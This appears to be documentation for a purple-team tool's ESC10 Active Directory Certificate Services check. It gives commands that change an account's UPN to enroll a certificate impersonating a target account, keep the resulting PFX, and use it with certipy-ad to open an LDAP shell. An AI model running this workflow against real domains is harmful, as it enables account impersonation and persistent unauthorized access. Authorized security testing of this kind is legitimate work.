# ESC10 Schannel proof and access lifecycle

The current ESC10 executor uses the scoped account's own certificate request.
That account must be allowed to change its UPN, and the DC must map a
UPN-bearing certificate to the selected target over LDAPS Schannel. The run
records the original UPN, changes it only for enrollment, restores it with an
independent read-back, and then proves the Schannel mapping.

```sh
purplesploit validate run ADCS-ESC10 \
  --domain <domain> --dc-ip <dc-ip> --user <enrolling-user> \
  --password '<private>' --target <ca-host> \
  --param ca=<ca-name> --param template=<client-auth-template> \
  --param impersonate=<target-account> --output <run-dir> --yes
```

The default run destroys the issued PFX after proof. Add `--retain-access` to
store the proved PFX privately while still restoring the account's original
UPN. A failed mapping, failed UPN restoration, or failed private store write
does not retain the PFX. The receipt shows `retained=true` only after success.

```sh
purplesploit validate creds list --output <run-dir>
purplesploit validate creds export <pfx-index> --output <run-dir> \
  --file <new-private-path.pfx>
```

The export creates a new `0600` file and refuses to overwrite an existing
path. The stored PFX can be used with a certificate-aware tool such as
`certipy-ad auth -pfx <new-private-path.pfx> -dc-ip <dc-ip> -ldap-shell
-ldap-scheme ldaps`. The PFX is not accepted by `--as-cred`; that selector
currently accepts password, hash, AES key, or Kerberos cache entries. This
ESC10 path is self-account only and does not implement a separate account
rewrite with another principal's credentials.
